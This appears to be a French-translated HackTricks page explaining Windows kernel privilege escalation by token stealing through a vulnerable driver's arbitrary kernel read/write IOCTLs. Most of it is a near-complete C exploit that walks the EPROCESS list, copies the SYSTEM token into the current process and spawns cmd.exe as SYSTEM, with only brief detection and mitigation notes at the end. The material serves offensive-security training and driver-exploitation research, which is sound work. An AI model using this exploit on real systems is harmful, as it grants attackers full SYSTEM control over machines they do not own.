# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Élévation de privilèges dans le noyau Windows : vol de jeton avec lecture/écriture arbitraire dans le noyau

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

Si un pilote vulnérable expose un IOCTL qui fournit à un attaquant des primitives de lecture et/ou d’écriture arbitraires dans le noyau, l’élévation au niveau NT AUTHORITY\SYSTEM peut souvent être obtenue en volant un jeton d’accès SYSTEM. Cette technique copie le pointeur Token d’un EPROCESS de processus SYSTEM dans l’EPROCESS du processus actuel.<sup>[[2]](#references)</sup>

Pourquoi cela fonctionne :
- Chaque processus possède une structure EPROCESS qui contient, entre autres champs, un Token (en réalité un EX_FAST_REF vers un objet jeton).
- Le processus SYSTEM (PID 4) détient un jeton avec tous les privilèges activés.
- Remplacer EPROCESS.Token du processus actuel par le pointeur vers le jeton SYSTEM fait immédiatement s’exécuter le processus actuel en tant que SYSTEM.<sup>[[1]](#references)</sup>

> Les décalages dans EPROCESS varient selon les versions de Windows. Déterminez-les dynamiquement (symboles) ou utilisez des constantes propres à chaque version. N’oubliez pas non plus que EPROCESS.Token est un EX_FAST_REF (les 3 bits de poids faible sont des indicateurs du compteur de références).

## <span class="translation-source-anchor" id="high-level-steps"></span>Étapes générales

1) Localisez la base de ntoskrnl.exe et résolvez l’adresse de PsInitialSystemProcess.
   - En mode utilisateur, utilisez NtQuerySystemInformation(SystemModuleInformation) ou EnumDeviceDrivers pour obtenir les bases des pilotes chargés.
   - Ajoutez le décalage de PsInitialSystemProcess (à partir des symboles ou de la rétro-ingénierie) à la base du noyau pour obtenir son adresse.
2) Lisez le pointeur à PsInitialSystemProcess → il s’agit d’un pointeur du noyau vers l’EPROCESS de SYSTEM.
3) À partir de l’EPROCESS de SYSTEM, lisez les décalages de UniqueProcessId et ActiveProcessLinks pour parcourir la liste doublement chaînée des structures EPROCESS (ActiveProcessLinks.Flink/Blink) jusqu’à trouver l’EPROCESS dont UniqueProcessId est égal à GetCurrentProcessId(). Conservez les deux :
   - EPROCESS_SYSTEM (pour SYSTEM)
   - EPROCESS_SELF (pour le processus actuel)
4) Lisez la valeur du jeton SYSTEM : Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Masquez les 3 bits de poids faible : Token_SYS_masked = Token_SYS & ~0xF (généralement ~0xF ou ~0x7 selon la compilation ; sur x64, les 3 bits de poids faible sont utilisés — masque 0xFFFFFFFFFFFFFFF8).
5) Option A (courante) : conservez les 3 bits de poids faible de votre jeton actuel et combinez-les avec le pointeur de SYSTEM pour préserver la cohérence du compteur de références intégré.
   - Mon_Jeton = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Réécrivez Token_NEW dans (EPROCESS_SELF + TokenOffset) à l’aide de votre primitive d’écriture dans le noyau.
7) Votre processus actuel s’exécute désormais en tant que SYSTEM. Vous pouvez éventuellement lancer un nouveau cmd.exe ou powershell.exe pour le confirmer.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudo-code

Voici un squelette qui n’utilise que deux IOCTL d’un pilote vulnérable : l’un pour lire 8 octets du noyau et l’autre pour en écrire 8. Remplacez-les par l’interface de votre pilote.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Décalages : utilisez `dt nt!_EPROCESS` dans WinDbg avec les fichiers PDB de la cible, ou un chargeur de symboles à l’exécution, pour obtenir les bons décalages. Ne les codez pas en dur sans vérification.
- Masque : sur x64, le jeton est un EX_FAST_REF ; les 3 bits de poids faible correspondent au compteur de références. Conserver les bits de poids faible d’origine de votre jeton évite les incohérences immédiates du compteur de références.
- Stabilité : privilégiez l’élévation du processus actuel ; si vous élevez un processus auxiliaire à courte durée de vie, vous risquez de perdre les privilèges SYSTEM à sa fermeture.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Détection et atténuation
- Le chargement de pilotes tiers non signés ou non fiables qui exposent des IOCTL puissants en est la cause fondamentale.
- La liste de blocage des pilotes du noyau (HVCI/CI), DeviceGuard et les règles de réduction de la surface d’attaque peuvent empêcher le chargement des pilotes vulnérables.
- Les solutions EDR peuvent surveiller les séquences d’IOCTL suspectes permettant des lectures/écritures arbitraires, ainsi que les échanges de jetons.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [HTB Reaper : fuite par chaîne de formatage + débordement de tampon sur la pile → ROP avec VirtualAlloc (RCE) et vol de jeton du noyau](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Développement d’exploits pour le noyau Windows (exemples de vol de jeton)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
